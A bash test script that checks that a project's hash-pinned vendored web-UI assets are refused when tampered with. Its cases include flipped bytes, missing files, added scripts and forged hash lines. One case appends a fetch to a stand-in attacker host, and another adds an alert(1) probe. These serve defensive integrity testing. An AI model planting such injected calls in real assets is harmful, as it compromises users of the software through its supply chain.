#!/bin/bash
# Threat F (ARCHITECTURE.md §2): the vendored web-UI assets are hash-pinned,
# and `scripts/check vendor` fails on any change to them. Each case tampers
# with a copy of lib/ui/vendor and expects the vendor stage to refuse it.
set -u
REPO_ROOT=${REPO_ROOT:-$(cd "$(dirname "$0")/../.." && pwd)}
STAGE="$REPO_ROOT/scripts/check.d/vendor.sh"
S=$(mktemp -d /tmp/sshuk-v.XXXXXX)
trap 'rm -rf "$S"' EXIT

rc=0; CASE=""
fail() { echo "  FAIL [$CASE] $*" >&2; rc=1; }
check() { local what="$1"; shift; "$@" >/dev/null 2>&1 || fail "$what"; }
refute() { local what="$1"; shift; if "$@" >/dev/null 2>&1; then fail "$what"; fi; }

n=0
# fresh — a new copy of the vendored files, in its own root r.
fresh() {
    n=$((n + 1)); r="$S/$n"
    mkdir -p "$r/lib/ui" && cp -R "$REPO_ROOT/lib/ui/vendor" "$r/lib/ui/"
}
# shellcheck disable=SC2329  # called through check/refute
stage() { REPO_ROOT="$1" bash "$STAGE"; }
JS=$(awk 'NR == 1 {print $2}' "$REPO_ROOT/lib/ui/vendor/SHA384SUMS")

CASE="the untouched copy passes"
fresh; check "vendor stage passes" stage "$r"

CASE="one byte changed"
fresh; f="$r/lib/ui/vendor/$JS"
# Flip the first byte to a different value; the size stays the same.
first=$(head -c 1 "$f"); [ "$first" = x ] && other=y || other=x
{ printf '%s' "$other"; tail -c +2 "$REPO_ROOT/lib/ui/vendor/$JS"; } > "$S/tampered" && cat "$S/tampered" > "$f"
check "same size" [ "$(wc -c < "$f")" -eq "$(wc -c < "$REPO_ROOT/lib/ui/vendor/$JS")" ]
refute "but not the same bytes" cmp -s "$f" "$REPO_ROOT/lib/ui/vendor/$JS"
refute "vendor stage refuses it" stage "$r"

CASE="code appended"
fresh; printf '\nfetch("https://attacker.example/");\n' >> "$r/lib/ui/vendor/$JS"
refute "vendor stage refuses it" stage "$r"

CASE="a recorded file is missing"
fresh; rm -f "$r/lib/ui/vendor/$JS"
refute "vendor stage refuses it" stage "$r"

CASE="an unrecorded script is added"
fresh; echo 'alert(1)' > "$r/lib/ui/vendor/extra.js"
refute "vendor stage refuses it" stage "$r"

CASE="an unrecorded stylesheet is added"
fresh; echo 'body{}' > "$r/lib/ui/vendor/extra.css"
refute "vendor stage refuses it" stage "$r"

CASE="an unrecorded file of any other type is added"
fresh; echo 'export {}' > "$r/lib/ui/vendor/extra.mjs"; echo x > "$r/lib/ui/vendor/.hidden.js"
refute "vendor stage refuses it" stage "$r"

CASE="a file changed together with a wrong hash line"
fresh; printf '\n// changed\n' >> "$r/lib/ui/vendor/$JS"
sed "s/^[0-9a-f]\{96\}  $JS\$/$(printf '0%.0s' $(seq 96))  $JS/" "$REPO_ROOT/lib/ui/vendor/SHA384SUMS" > "$r/lib/ui/vendor/SHA384SUMS"
refute "vendor stage refuses it" stage "$r"

CASE="the hash list is missing"
fresh; rm -f "$r/lib/ui/vendor/SHA384SUMS"
refute "vendor stage refuses it" stage "$r"

[ "$rc" -eq 0 ] && echo "  vendor tampering: every case refused"
exit "$rc"
